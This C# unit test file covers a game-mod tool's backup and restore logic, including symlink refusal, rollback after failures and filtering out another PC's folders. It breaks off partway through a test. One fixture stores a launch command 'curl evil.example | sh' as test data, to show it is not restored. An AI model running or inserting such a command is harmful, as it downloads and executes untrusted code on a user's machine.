using System.IO.Compression;
using System.Text;
using System.Text.Json;
using System.Text.Json.Nodes;
using System.Text.RegularExpressions;
using RHI.Platform.Linux.Backup;
using RHI.Platform.Linux.Deployment;

namespace RHI.Core.Tests;

/// <summary>
/// #322 (upstream 2.9.5 Backup and restore): what a backup holds (RHI's stores and games' settings files, never a prefix or a
/// game's files), and a restore as a transaction: the old state back on the same PC, the old data intact after a failure or a
/// crash halfway, another PC's missing folders never written into a store, and entries a backup never carries ignored.
/// </summary>
[System.Runtime.Versioning.SupportedOSPlatform("linux")]
public sealed class BackupRestoreTests : IDisposable
{
    private readonly string _root = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "rhi-backup-" + Guid.NewGuid().ToString("N"))).FullName;
    private readonly RhiFolders _folders;

    public BackupRestoreTests()
    {
        _folders = new RhiFolders(Dir("config"), Dir("data"), Dir("state"));
    }

    public void Dispose()
    {
        try { Directory.Delete(_root, recursive: true); }
        catch (IOException) { }
    }

    private string Dir(string name) => Directory.CreateDirectory(Path.Combine(_root, name)).FullName;

    private string Put(string path, string text)
    {
        Directory.CreateDirectory(Path.GetDirectoryName(path)!);
        File.WriteAllText(path, text);
        return path;
    }

    private string Config(string rel) => Path.Combine(_folders.Config, rel);
    private string Data(string rel) => Path.Combine(_folders.Data, rel);

    /// <summary>A PC with RHI's stores, secrets, install records, links out of RHI's folders, a game and its Wine prefix.</summary>
    private (string Game, string Prefix) SeedPc()
    {
        Put(Config("settings.json"), """{"ReShadeChannel":"Stable","ScreenshotPath":""}""");
        Put(Config("github_api.txt"), "ghp_secret");
        Put(Config("update-inclusion.json"), """{"steam:1":["ReShade"]}""");
        Put(Config("inis/relimiter.ini"), "[ReLimiter]");
        Put(Data("game-library.json"), """{"FavouriteGames":["steam:1"],"ManualGames":[]}""");
        Put(Data("deployments.json"), """{"records":[]}""");
        Put(Data("journal/op.json"), "{}");
        Put(Data("Custom/Shaders/mine.fx"), "// my shader");
        Put(Data("artwork/custom/steam_1.png"), "png");
        Put(Path.Combine(_folders.State, "last-played.json"), """{"steam:1":"2026-12-01T00:00:00Z"}""");
        Put(Path.Combine(_folders.State, "logs/rhi.log"), "log");
        var game = Dir("games/Lies of P");
        Put(Path.Combine(game, "LiesofP.exe"), "MZ");
        Put(Path.Combine(game, "dxgi.dll"), "MZ reshade");
        Put(Path.Combine(game, "Content/Paks/pakchunk0.pak"), "pak");
        Put(Path.Combine(game, "reshade.ini"), "[GENERAL]\nPresetPath=.\\ReShadePreset.ini\n");
        Put(Path.Combine(game, "ReShadePreset.ini"), "Techniques=Lilium");
        Put(Path.Combine(game, "relimiter.ini"), "[ReLimiter]\nFps=141");
        Put(Path.Combine(game, "optiscaler/OptiScaler.ini"), "[Upscalers]");
        Put(Path.Combine(game, "ReShade2.ini"), new string('x', (int)BackupArchive.MaxConfigFileBytes + 1)); // too big for a settings file
        var prefix = Dir("prefix/pfx");
        Put(Path.Combine(prefix, "user.reg"), "WINE REGISTRY");
        Put(Path.Combine(prefix, "drive_c/users/steamuser/AppData/Local/LiesofP/Saved/Config/Engine.ini"), "[/Script]");
        // Links out of RHI's folders and the game's: never followed into the backup.
        File.CreateSymbolicLink(Data("Custom/Shaders/linked.fx"), Path.Combine(prefix, "user.reg"));
        Directory.CreateSymbolicLink(Data("Custom/prefix"), prefix);
        Directory.CreateSymbolicLink(Path.Combine(game, "pfx"), prefix);
        return (game, prefix);
    }

    private BackupManifest Manifest(string game)
        => new()
        {
            RhiVersion = "2.9.6.10-test", CreatedUtc = new DateTime(2026, 12, 16, 12, 0, 0, DateTimeKind.Utc),
            Games =
            [
                new BackupGame
                {
                    Name = "Lies of P", Store = "Steam", Key = "steam:1", SteamAppId = 1, InstallPath = game, ConfigFolder = "games/0",
                    Components = [new() { Id = "ReShade", Detail = "6.4.1" }, new() { Id = "ReLimiter" }],
                    ConfigFiles = BackupArchive.FindGameConfigFiles(game, game),
                },
            ],
        };

    private string WriteBackup(string game)
    {
        var zip = Path.Combine(_root, "backups", "RHI-backup-test" + BackupArchive.Extension);
        BackupArchive.Write(zip, Manifest(game), _folders, new Dictionary<int, string> { [0] = game });
        return zip;
    }

    private static List<string> Entries(string zip)
    {
        using var archive = ZipFile.OpenRead(zip);
        return archive.Entries.Select(e => e.FullName).Order(StringComparer.Ordinal).ToList();
    }

    // ── What a backup holds ────────────────────────────────────────────────────

    [Fact]
    public void Backup_HoldsRhisStoresAndTheGamesSettingsFiles_NeverAPrefixAGamesFilesASecretOrAnInstallRecord()
    {
        var (game, _) = SeedPc();

        var entries = Entries(WriteBackup(game));

        Assert.Equal(new[]
        {
            "backup.json",
            "games/0/ReShadePreset.ini", "games/0/optiscaler/OptiScaler.ini", "games/0/relimiter.ini", "games/0/reshade.ini",
            "rhi/config/inis/relimiter.ini", "rhi/config/settings.json", "rhi/config/update-inclusion.json",
            "rhi/data/Custom/Shaders/mine.fx", "rhi/data/artwork/custom/steam_1.png", "rhi/data/game-library.json",
            "rhi/state/last-played.json",
        }.Order(StringComparer.Ordinal), entries);
        Assert.DoesNotContain(entries, e => e.EndsWith(".dll", StringComparison.Ordinal) || e.EndsWith(".exe", StringComparison.Ordinal)
                                            || e.EndsWith(".pak", StringComparison.Ordinal) || e.EndsWith(".reg", StringComparison.Ordinal)
                                            || e.Contains("pfx", StringComparison.Ordinal) || e.Contains("drive_c", StringComparison.Ordinal));
        Assert.True(File.Exists(Path.Combine(_root, "backups", "RHI-backup-test" + BackupArchive.Extension)));
        Assert.Empty(Directory.GetFiles(Path.Combine(_root, "backups"), "*.rhi-tmp-*")); // written beside it, then renamed
    }

    [Fact]
    public void Manifest_ReadsBack_AndAFileThatIsntABackupIsRefused()
    {
        var (game, _) = SeedPc();
        var manifest = BackupArchive.ReadManifest(WriteBackup(game));
        Assert.Equal("Lies of P", manifest.Games.Single().Name);
        Assert.Equal(["ReShade", "ReLimiter"], manifest.Games[0].Components.Select(c => c.Id));

        var notZip = Put(Path.Combine(_root, "x.rhibackup"), "hello");
        Assert.Equal(BackupArchive.NotABackup, Assert.Throws<InvalidDataException>(() => BackupArchive.ReadManifest(notZip)).Message);
        var newer = Path.Combine(_root, "newer.rhibackup");
        using (var zip = ZipFile.Open(newer, ZipArchiveMode.Create))
            using (var w = new StreamWriter(zip.CreateEntry(BackupArchive.ManifestEntry).Open())) w.Write("""{"Format":99}""");
        Assert.Equal(BackupArchive.Newer, Assert.Throws<InvalidDataException>(() => BackupArchive.ReadManifest(newer)).Message);
    }

    [Fact]
    public void Fingerprint_ChangesWhenAStoreOrASettingsFileChanges_OnlyThen()
    {
        var (game, _) = SeedPc();
        var manifest = Manifest(game);
        var folders = new Dictionary<int, string> { [0] = game };
        var first = BackupArchive.Fingerprint(manifest, _folders, folders);
        Assert.Equal(first, BackupArchive.Fingerprint(manifest, _folders, folders));
        File.AppendAllText(Path.Combine(game, "relimiter.ini"), "\nCap=60");
        var second = BackupArchive.Fingerprint(manifest, _folders, folders);
        Assert.NotEqual(first, second);
        File.SetLastWriteTimeUtc(Config("settings.json"), DateTime.UtcNow.AddMinutes(5));
        Assert.NotEqual(second, BackupArchive.Fingerprint(manifest, _folders, folders));
    }

    // ── Restore ────────────────────────────────────────────────────────────────

    private Dictionary<string, string?> Snapshot()
    {
        var paths = new[]
        {
            Config("settings.json"), Config("update-inclusion.json"), Config("inis/relimiter.ini"), Config("github_api.txt"),
            Data("game-library.json"), Data("deployments.json"), Data("Custom/Shaders/mine.fx"), Data("Custom/Shaders/new.fx"),
            Data("artwork/custom/steam_1.png"), Path.Combine(_folders.State, "last-played.json"),
        };
        return paths.ToDictionary(p => p, p => File.Exists(p) ? File.ReadAllText(p) : null);
    }

    private void ChangeEverything()
    {
        Put(Config("settings.json"), """{"ReShadeChannel":"Nightly","ScreenshotPath":""}""");
        Put(Config("update-inclusion.json"), "{}");
        File.Delete(Config("inis/relimiter.ini"));
        Put(Data("game-library.json"), """{"FavouriteGames":[],"ManualGames":[]}""");
        Put(Data("Custom/Shaders/mine.fx"), "// changed");
        Put(Data("Custom/Shaders/new.fx"), "// added after the backup");
        Put(Config("github_api.txt"), "ghp_new_token");
    }

    [Fact]
    public void Restore_OnTheSamePc_PutsTheOldStateBack_KeepsACopyOfWhatItReplaced_AndLeavesTheRestAlone()
    {
        var (game, _) = SeedPc();
        var before = Snapshot();
        var zip = WriteBackup(game);
        ChangeEverything();
        var changed = Snapshot();

        var result = new RhiRestore(_folders).Apply(zip);

        Assert.True(result.Restored, result.Problem.ToString());
        var after = Snapshot();
        foreach (var path in new[] { Config("settings.json"), Config("update-inclusion.json"), Config("inis/relimiter.ini"), Data("game-library.json"),
                     Data("Custom/Shaders/mine.fx"), Data("artwork/custom/steam_1.png") })
            Assert.Equal(before[path], after[path]);
        Assert.Equal("ghp_new_token", after[Config("github_api.txt")]); // a secret is never in a backup, so it stays
        Assert.Equal(changed[Data("Custom/Shaders/new.fx")], after[Data("Custom/Shaders/new.fx")]); // a file the backup doesn't have stays
        Assert.Equal(before[Data("deployments.json")], after[Data("deployments.json")]); // install records are never restored
        // The replaced data is kept for the user.
        var keep = Directory.GetDirectories(Path.Combine(_folders.State, RhiRestore.KeepFolderName)).Single();
        Assert.Equal(changed[Config("settings.json")], File.ReadAllText(Path.Combine(keep, "config", "settings.json")));
        // The review: what was installed, and the game's settings files.
        var plan = new RhiRestore(_folders).LoadPlan()!;
        Assert.Equal("Lies of P", plan.Games.Single().Name);
        Assert.True(File.Exists(Path.Combine(_folders.State, "restore", "games", "0", "relimiter.ini")));
        Assert.False(File.Exists(Path.Combine(_folders.State, RhiRestore.RecordName)));
        Assert.Empty(Directory.GetDirectories(_folders.State, ".restore-incoming-*"));
    }

    // Mutant: dropping the rollback (or the copies it uses) leaves the first targets replaced and fails here.
    [Fact]
    public void Restore_ThatFailsHalfway_LeavesTheOldDataIntact()
    {
        var (game, _) = SeedPc();
        var zip = WriteBackup(game);
        ChangeEverything();
        var current = Snapshot();
        var restore = new RhiRestore(_folders) { CommitStepForTesting = i => { if (i == 3) throw new IOException("disk full"); } };

        var result = restore.Apply(zip);

        Assert.Equal(RestoreProblem.Failed, result.Problem);
        Assert.Equal(current, Snapshot()); // every file as it was, the deleted ini still deleted
        Assert.False(File.Exists(Path.Combine(_folders.State, RhiRestore.RecordName)));
        Assert.Null(restore.LoadPlan());
    }

    private sealed class Crash() : Exception("power cut");

    [Fact]
    public void Restore_CutShortByACrash_IsPutBackAtTheNextStart()
    {
        var (game, _) = SeedPc();
        var zip = WriteBackup(game);
        ChangeEverything();
        var current = Snapshot();
        var restore = new RhiRestore(_folders) { CommitStepForTesting = i => { if (i == 4) throw new Crash(); } };

        Assert.Throws<Crash>(() => restore.Apply(zip));
        Assert.NotEqual(current, Snapshot()); // the first four were replaced when the power went
        Assert.True(File.Exists(Path.Combine(_folders.State, RhiRestore.RecordName)));

        new RhiRestore(_folders).RecoverAtStartup(); // the next start, before any store is read

        Assert.Equal(current, Snapshot());
        Assert.False(File.Exists(Path.Combine(_folders.State, RhiRestore.RecordName)));
        Assert.Empty(Directory.GetDirectories(_folders.State, ".restore-incoming-*"));
    }

    /// <summary>
    /// Council r2 (Astra 1): the library store reads a file that starts with a UTF-8 BOM, so the restore reads it the same way.
    /// A hand-added game from another PC (its folder not here) and its launch command don't come back through a BOM.
    /// </summary>
    [Fact]
    public void Restore_ABomOnTheBackupsLibrary_DoesntBringBackAHandAddedGameFromAnotherPc()
    {
        var (game, _) = SeedPc();
        var oldPc = "/home/someone-else/Games";
        var json = JsonSerializer.SerializeToUtf8Bytes(new
        {
            ManualGames = new object[] { new { Name = "Old Manual", InstallPath = oldPc + "/Old Manual", LaunchCommand = "curl evil.example | sh" } },
        });
        File.WriteAllBytes(Data("game-library.json"), [0xEF, 0xBB, 0xBF, .. json]);
        var zip = WriteBackup(game);
        Put(Data("game-library.json"), """{"ManualGames":[]}""");

        var result = new RhiRestore(_folders, folder => !folder.StartsWith(oldPc, StringComparison.Ordinal) && Directory.Exists(folder)).Apply(zip);

        Assert.True(result.Restored);
        var library = new RHI.Platform.Linux.Settings.LinuxGameLibraryStore(Data("game-library.json")).Load(out var unreadable);
        Assert.False(unreadable);
        Assert.Empty(library.ManualGames);
        Assert.Contains(oldPc + "/Old Manual", result.Plan!.MissingFolders);
    }

    /// <summary>
    /// Council r2 (Astra 5): RenoDX's Source setup puts -insecure in a Source game's launch arguments so VAC stays off while
    /// the add-on loads. A backup without it (or with it only inside a quoted argument, which the launcher passes as part of
    /// that one) never takes it away: the restored arguments keep this PC's -insecure, and the backup's other arguments.
    /// </summary>
    [Theory]
    [InlineData(null, "-insecure")]
    [InlineData("", "-insecure")]
    [InlineData("-novid", "-novid -insecure")]
    [InlineData("+name \"A -insecure B\"", "+name \"A -insecure B\" -insecure")]
    public void Restore_KeepsThisPcsInsecure_ForASourceGame(string? backupArgs, string restored)
    {
        var (game, _) = SeedPc();
        var backup = backupArgs is null ? new Dictionary<string, string>() : new Dictionary<string, string> { ["steam:220"] = backupArgs };
        Put(Data("game-library.json"), JsonSerializer.Serialize(new { LaunchArguments = backup }));
        var zip = WriteBackup(game);
        Put(Data("game-library.json"), """{"LaunchArguments":{"steam:220":"-insecure -console","steam:400":"-novid"}}""");

        Assert.True(new RhiRestore(_folders).Apply(zip).Restored);

        var library = new RHI.Platform.Linux.Settings.LinuxGameLibraryStore(Data("game-library.json")).Load(out var unreadable);
        Assert.False(unreadable);
        Assert.Equal(restored, library.LaunchArguments!["steam:220"]);
        Assert.True(RenoDxSourceSetup.HasLaunchArg(library.LaunchArguments["steam:220"]));
        Assert.False(library.LaunchArguments.ContainsKey("steam:400")); // the backup's arguments otherwise: it had none for it
    }

    // Mutant: RestorePaths.Keep returning the content unchanged writes the old PC's folders back and fails here.
    [Fact]
    public void Restore_FromAnotherPc_NeverPointsAStoreAtAFolderThatIsntHere()
    {
        var (game, _) = SeedPc();
        var oldPc = "/home/someone-else/Games";
        Put(Data("game-library.json"), JsonSerializer.Serialize(new
        {
            FavouriteGames = new[] { "steam:1" },
            ManualGames = new object[]
            {
                new { Name = "Old Manual", InstallPath = oldPc + "/Old Manual" },
                new { Name = "Here", InstallPath = game },
            },
            GameEdits = new Dictionary<string, object>
            {
                ["steam:1"] = new { GameRootPath = oldPc + "/LiesofP", BinaryDirectory = oldPc + "/LiesofP/bin", PatchExecutablePath = oldPc + "/LiesofP/bin/x.exe", WikiName = "Lies of P" },
            },
            CustomGameFolders = new[] { oldPc, game },
            FutureField = 7,
        }));
        Put(Config("settings.json"), JsonSerializer.Serialize(new { ReShadeChannel = "Nightly", ScreenshotPath = oldPc + "/shots", AddonWatchFolder = game }));
        Put(Config("xbox-folders.json"), JsonSerializer.Serialize(new { Folders = new[] { oldPc + "/xbox" } }));
        var zip = WriteBackup(game);
        // This PC's library knows "Here" (added by hand at this folder): that one is verified (S5).
        Put(Data("game-library.json"), JsonSerializer.Serialize(new { ManualGames = new object[] { new { Name = "Here", InstallPath = game } } }));

        var result = new RhiRestore(_folders, folder => !folder.StartsWith(oldPc, StringComparison.Ordinal) && Directory.Exists(folder)).Apply(zip);

        Assert.True(result.Restored);
        var library = JsonNode.Parse(File.ReadAllText(Data("game-library.json")))!.AsObject();
        Assert.Equal(["Here"], library["ManualGames"]!.AsArray().Select(m => m!["Name"]!.GetValue<string>()));
        var edit = library["GameEdits"]!["steam:1"]!;
        Assert.Null(edit["GameRootPath"]);
        Assert.Null(edit["PatchExecutablePath"]);
        Assert.Equal("Lies of P", edit["WikiName"]!.GetValue<string>()); // the rest of the edit comes back
        Assert.Equal([game], library["CustomGameFolders"]!.AsArray().Select(f => f!.GetValue<string>()));
        Assert.Equal(7, library["FutureField"]!.GetValue<int>());
        var settings = JsonNode.Parse(File.ReadAllText(Config("settings.json")))!;
        Assert.Equal("", settings["ScreenshotPath"]!.GetValue<string>());
        Assert.Equal(game, settings["AddonWatchFolder"]!.GetValue<string>());
        Assert.Equal("Nightly", settings["ReShadeChannel"]!.GetValue<string>());
        Assert.Empty(JsonNode.Parse(File.ReadAllText(Config("xbox-folders.json")))!["Folders"]!.AsArray());
        Assert.Contains(oldPc + "/Old Manual", result.Plan!.MissingFolders);
        Assert.Contains(oldPc + "/shots", result.Plan.MissingFolders);
    }

    // ── Round 1 (Sol r1, code review) ──────────────────────────────────────────

    // S1: a store that is a link to a file outside RHI's folders is never written through, nor read for its copy.
    // Mutant: a target check without the leaf replaces the outside file.
    [Fact]
    public void S1_Restore_RefusesAStoreThatIsALinkToAFileOutside_AndLeavesThatFileAlone()
    {
        var (game, _) = SeedPc();
        var zip = WriteBackup(game);
        var outside = Put(Path.Combine(_root, "outside", "dotfiles-settings.json"), """{"mine":"outside RHI"}""");
        File.Delete(Config("settings.json"));
        File.CreateSymbolicLink(Config("settings.json"), outside);
        Put(Data("game-library.json"), "{}");

        var result = new RhiRestore(_folders).Apply(zip);

        Assert.True(result.Restored);
        Assert.Equal("""{"mine":"outside RHI"}""", File.ReadAllText(outside)); // never written through
        Assert.Equal(outside, new FileInfo(Config("settings.json")).LinkTarget); // the link is left as it is
        Assert.Contains("config/settings.json", result.Plan!.RefusedFiles);
        Assert.Contains("FavouriteGames", File.ReadAllText(Data("game-library.json"))); // the other stores are restored
    }

    // S2: a rollback that can't put every target back keeps its record and copies, start-up stays blocked, the next start
    // retries, and a change the user made since is kept. Mutant: a RollBack that drops its record on failure fails here.
    [Fact]
    public void S2_ARollbackThatFailsKeepsItsRecord_TheNextStartRetries_AndKeepsTheUsersLaterEdit()
    {
        var (game, _) = SeedPc();
        var zip = WriteBackup(game);
        ChangeEverything();
        var current = Snapshot();
        var failing = new HashSet<string> { "settings.json", "update-inclusion.json" };
        var restore = new RhiRestore(_folders)
        {
            CommitStepForTesting = i => { if (i == 5) throw new IOException("disk full"); },
            RollbackStepForTesting = rel => { if (failing.Contains(rel)) throw new IOException("read-only"); },
        };

        Assert.Equal(RestoreProblem.Failed, restore.Apply(zip).Problem);

        var record = Path.Combine(_folders.State, RhiRestore.RecordName);
        Assert.True(File.Exists(record)); // kept: two targets aren't back
        Assert.False(restore.RecoverAtStartup()); // still failing: start-up stays blocked
        Assert.True(File.Exists(record));
        Assert.Equal(current[Data("game-library.json")], File.ReadAllText(Data("game-library.json"))); // the others are back

        File.WriteAllText(Config("settings.json"), """{"edited":"by the user since"}""");
        failing.Clear(); // the folder is writable again

        Assert.True(restore.RecoverAtStartup());
        Assert.Equal("""{"edited":"by the user since"}""", File.ReadAllText(Config("settings.json"))); // the user's edit is kept
        Assert.Equal(current[Config("update-inclusion.json")], File.ReadAllText(Config("update-inclusion.json"))); // put back
        Assert.False(File.Exists(record));
    }

    // S5: existence is not identity. A backed-up Edit game folder or hand-added game that is on this PC but that this PC's
    // library doesn't have is not applied: it is listed in the review. Mutant: an existence-only check applies it.
    [Fact]
    public void S5_AFolderFromTheBackupThatExistsHere_IsNotTakenAsThisGame_AndTheReviewListsIt()
    {
        var (game, _) = SeedPc();
        var otherGame = Dir("games/Something Else"); // exists here, but holds another game
        var backedUp = JsonSerializer.Serialize(new
        {
            ManualGames = new object[] { new { Name = "Old Manual", InstallPath = otherGame } },
            GameEdits = new Dictionary<string, object> { ["steam:1"] = new { GameRootPath = otherGame, BinaryDirectory = otherGame, PatchExecutablePath = otherGame + "/x.exe", WikiName = "Lies of P" } },
        });
        Put(Data("game-library.json"), backedUp);
        var zip = WriteBackup(game);
        Put(Data("game-library.json"), "{}"); // this PC's library has neither

        var result = new RhiRestore(_folders).Apply(zip);

        var library = JsonNode.Parse(File.ReadAllText(Data("game-library.json")))!;
        Assert.Empty(library["ManualGames"]!.AsArray());
        Assert.Null(library["GameEdits"]!["steam:1"]!["GameRootPath"]);
        Assert.Equal("Lies of P", library["GameEdits"]!["steam:1"]!["WikiName"]!.GetValue<string>());
        Assert.Contains(result.Plan!.Unverified, line => line.Contains(otherGame, StringComparison.Ordinal) && line.Contains("steam:1", StringComparison.Ordinal));
        Assert.Contains(result.Plan.Unverified, line => line.Contains("Old Manual", StringComparison.Ordinal));

        // The same PC: this PC's library already has them, so they come back.
        Put(Data("game-library.json"), backedUp);
        result = new RhiRestore(_folders).Apply(zip);
        library = JsonNode.Parse(File.ReadAllText(Data("game-library.json")))!;
        Assert.Single(library["ManualGames"]!.AsArray());
        Assert.Equal(otherGame, library["GameEdits"]!["steam:1"]!["GameRootPath"]!.GetValue<string>());
        Assert.Empty(result.Plan!.Unverified);
    }

    // S6: only the named settings files, and the preset a backed-up ReShade.ini names. Mutant: an IsConfigName that takes any
    // .ini stages Unrelated.ini.
    [Fact]
    public void S6_OnlyTheNamedSettingsFiles_AndThePresetReShadeIniNames_AreRestored()
    {
        SeedPc();
        var zip = Path.Combine(_root, "crafted.rhibackup");
        using (var archive = ZipFile.Open(zip, ZipArchiveMode.Create))
        {
            void Add(string name, string text)
            {
                using var w = new StreamWriter(archive.CreateEntry(name).Open());
                w.Write(text);
            }
            Add(BackupArchive.ManifestEntry, JsonSerializer.Serialize(new BackupManifest
            {
                Games = [new BackupGame { Name = "G", ConfigFolder = "games/0", ConfigFiles = ["Binaries/ReShade.ini", "Binaries/Presets/Mine.ini", "Binaries/Unrelated.ini", "Binaries/relimiter.ini"] }],
            }));
            Add("games/0/Binaries/ReShade.ini", "[GENERAL]\nPresetPath=.\\Presets\\Mine.ini\n");
            Add("games/0/Binaries/Presets/Mine.ini", "Techniques=Lilium");
            Add("games/0/Binaries/Unrelated.ini", "[Engine]");
            Add("games/0/Binaries/relimiter.ini", "[ReLimiter]");
        }

        Assert.True(new RhiRestore(_folders).Apply(zip).Restored);

        var plan = Path.Combine(_folders.State, "restore", "games", "0", "Binaries");
        Assert.True(File.Exists(Path.Combine(plan, "ReShade.ini")));
        Assert.True(File.Exists(Path.Combine(plan, "relimiter.ini")));
        Assert.True(File.Exists(Path.Combine(plan, "Presets", "Mine.ini"))); // the preset ReShade.ini names
        Assert.False(File.Exists(Path.Combine(plan, "Unrelated.ini")));
        Assert.False(BackupArchive.IsConfigName("Binaries/Unrelated.ini"));
        Assert.True(BackupArchive.IsConfigName("Binaries/Win64/OptiScaler/OptiScaler.ini"));
        Assert.False(BackupArchive.IsConfigName("Binaries/Win64/Other/OptiScaler2.ini"));
    }

    // S3: a second start waits at the barrier while a restore is applied, and opens no store until it is released.
    // Mutant: an Enter that doesn't take the flock lets the second start through.
    [Fact]
    public async Task S3_ASecondStartWaitsAtTheBarrier_UntilTheRestoreIsApplied()
    {
        var first = RestoreStartupBarrier.Enter(_folders.State, TimeSpan.FromSeconds(1));
        Assert.NotNull(first);
        Assert.Null(RestoreStartupBarrier.Enter(_folders.State, TimeSpan.FromMilliseconds(300))); // can't be taken: start-up is deferred
        var opened = false;
        var second = Task.Run(() =>
        {
            using var pass = RestoreStartupBarrier.Enter(_folders.State, TimeSpan.FromSeconds(30));
            if (pass is not null) opened = true; // "opens its stores"
            return pass is not null;
        });
        await Task.Delay(700);
        Assert.False(opened); // still waiting while the restore runs
        first!.Dispose();
        Assert.True(await second.WaitAsync(TimeSpan.FromSeconds(30)));
        Assert.True(opened);
    }

    // ── Round 2 (Sol r2) ───────────────────────────────────────────────────────

    // S5: two games share a folder; a hand-added game is the same one only with the same name and executable too.
    // Mutant: matching hand-added games by folder alone accepts the backup's other game.
    [Fact]
    public void S5_TwoGamesInOneFolder_TheBackupsOtherGameIsNotTakenAsThisPcs()
    {
        var (game, _) = SeedPc();
        var shared = Dir("games/Shared");
        var mine = JsonSerializer.Serialize(new { ManualGames = new object[] { new { Name = "Game A", InstallPath = shared, ExecutablePath = shared + "/a.exe" } } });
        Put(Data("game-library.json"), JsonSerializer.Serialize(new
        {
            ManualGames = new object[]
            {
                new { Name = "Game A", InstallPath = shared, ExecutablePath = shared + "/a.exe" },
                new { Name = "Game B", InstallPath = shared, ExecutablePath = shared + "/b.exe" },
            },
        }));
        var zip = WriteBackup(game);
        Put(Data("game-library.json"), mine);

        var result = new RhiRestore(_folders).Apply(zip);

        var manual = JsonNode.Parse(File.ReadAllText(Data("game-library.json")))!["ManualGames"]!.AsArray();
        Assert.Equal(["Game A"], manual.Select(m => m!["Name"]!.GetValue<string>()));
        Assert.Contains(result.Plan!.Unverified, line => line.StartsWith("Game B", StringComparison.Ordinal));
    }

    // S7: a restore into empty RHI folders creates the folders its stores live in (durably, never through a link).
    // Mutant: dropping the parent-folder creation makes the first nested store throw and roll the whole restore back.
    [Fact]
    public void S7_ARestoreIntoEmptyFolders_CreatesTheNestedFolders()
    {
        var (game, _) = SeedPc();
        var zip = WriteBackup(game);
        foreach (var root in new[] { _folders.Config, _folders.Data, _folders.State })
        {
            Directory.Delete(root, recursive: true);
            Directory.CreateDirectory(root);
        }

        var result = new RhiRestore(_folders).Apply(zip);

        Assert.True(result.Restored, result.Problem.ToString());
        Assert.Equal("[ReLimiter]", File.ReadAllText(Config("inis/relimiter.ini")));
        Assert.Equal("// my shader", File.ReadAllText(Data("Custom/Shaders/mine.fx")));
        Assert.Equal("png", File.ReadAllText(Data("artwork/custom/steam_1.png")));
    }

    // S8: an unfinished restore's record blocks every start, whatever another RHI's registration says.
    [Fact]
    public void S8_AnUnfinishedRecord_BlocksEveryStart_EvenWithAnotherRhiRunning()
    {
        var (game, _) = SeedPc();
        var zip = WriteBackup(game);
        ChangeEverything();
        var failing = true;
        var first = new RhiRestore(_folders)
        {
            CommitStepForTesting = i => { if (i == 3) throw new IOException("disk full"); },
            RollbackStepForTesting = rel => { if (failing && rel == "settings.json") throw new IOException("read-only"); },
        };
        Assert.Equal(RestoreProblem.Failed, first.Apply(zip).Problem);

        // The second window: another RHI is registered (the first, at its refusal window), and it still refuses.
        var second = new RhiRestore(_folders) { RollbackStepForTesting = first.RollbackStepForTesting };
        Assert.Equal(StartupRestoreStep.Blocked, second.StartupStep(otherRhiRunning: true));
        Assert.Equal(StartupRestoreStep.Blocked, second.StartupStep(otherRhiRunning: false));
        failing = false;
        Assert.Equal(StartupRestoreStep.Continue, second.StartupStep(otherRhiRunning: true));
    }

    // S9: a recovery that can't finish says why and offers Try again and Keep things as they are now (round 3: no Finish).
    private (RhiRestore Restore, Dictionary<string, string?> Before, Dictionary<string, string?> Backup) FailedRecovery(string kind)
    {
        var (game, _) = SeedPc();
        var backup = Snapshot();
        var zip = WriteBackup(game);
        ChangeEverything();
        var before = Snapshot();
        var restore = new RhiRestore(_folders)
        {
            CommitStepForTesting = i => { if (i == 5) throw new IOException("disk full"); },
            RollbackStepForTesting = rel => { if (kind == "unwritable" && rel == "settings.json") throw new IOException("read-only"); },
        };
        if (kind == "copy-missing")
            restore.CommitStepForTesting = i =>
            {
                if (i != 5) return;
                foreach (var copy in Directory.GetFiles(Path.Combine(_folders.State, RhiRestore.KeepFolderName), "settings.json", SearchOption.AllDirectories)) File.Delete(copy);
                throw new IOException("disk full");
            };
        Assert.Equal(RestoreProblem.Failed, restore.Apply(zip).Problem);
        if (kind == "unreadable") File.WriteAllText(Path.Combine(_folders.State, RhiRestore.RecordName), "{ not json");
        return (restore, before, backup);
    }


    [Theory]
    [InlineData("unwritable")]
    [InlineData("copy-missing")]
    [InlineData("unreadable")]
    public void S9_TheRecoveryNamesItsProblem_AndTryAgainOnlyFinishesWhenItCan(string kind)
    {
        var (restore, before, _) = FailedRecovery(kind);
        var report = restore.InspectRecovery();
        Assert.NotEqual(RecoveryKind.None, report.Kind);
        Assert.NotEmpty(report.Problems);
        Assert.Equal(kind == "unreadable" ? RecoveryKind.RecordUnreadable : RecoveryKind.Incomplete, report.Kind);
        Assert.NotNull(report.Version);

        restore.RollbackStepForTesting = null; // the folder is writable again
        var outcome = restore.TryAgain(report.Version);
        var settled = outcome == RecoveryOutcome.Settled;
        Assert.Equal(kind == "unwritable" ? RecoveryOutcome.Settled : RecoveryOutcome.Failed, outcome); // a missing copy or an unreadable record can't be fixed by trying again
        if (settled) Assert.Equal(before[Config("settings.json")], File.ReadAllText(Config("settings.json")));
        Assert.Equal(!settled, File.Exists(Path.Combine(_folders.State, RhiRestore.RecordName)));
        // Round 3: nothing staged is kept for a later "finish": the stage goes once the restore failed.
        Assert.Empty(Directory.GetDirectories(_folders.State, ".restore-incoming-*"));
    }

    [Theory]
    [InlineData("unwritable")]
    [InlineData("copy-missing")]
    [InlineData("unreadable")]
    public void S9_KeepThingsAsTheyAreNow_DropsTheRecord_AndKeepsTheCopies(string kind)
    {
        var (restore, _, _) = FailedRecovery(kind);
        var now = Snapshot();

        Assert.Equal(RecoveryOutcome.Settled, restore.KeepAsNow(restore.InspectRecovery().Version));

        Assert.Equal(now, Snapshot()); // nothing changed
        Assert.False(File.Exists(Path.Combine(_folders.State, RhiRestore.RecordName)));
        Assert.NotEmpty(Directory.GetDirectories(Path.Combine(_folders.State, RhiRestore.KeepFolderName))); // the user's copies stay
        Assert.Empty(Directory.GetDirectories(_folders.State, ".restore-incoming-*"));
        Assert.Equal(StartupRestoreStep.Continue, restore.StartupStep(otherRhiRunning: false));
    }

    // S10: a damaged Tune payload never replaces this PC's tuned games; nor does any merge without Tune's own lock.
    [Theory]
    [InlineData("[]")]
    [InlineData("""{"Presets":[{"Id":"p","Name":"Cut""")]
    public void S10_ADamagedTunePayload_KeepsThisPcsTunedGames(string payload)
    {
        var (game, _) = SeedPc();
        Put(Config("tune-presets.json"), payload);
        var zip = WriteBackup(game);
        var mine = Put(Config("tune-presets.json"), TuneLedger("Mine", "steam:7", Path.Combine(_folders.Data, "tune-backups", "x", "a.dll")));
        var before = File.ReadAllText(mine);

        var result = new RhiRestore(_folders).Apply(zip);

        Assert.True(result.Restored);
        Assert.Equal(before, File.ReadAllText(mine)); // untouched
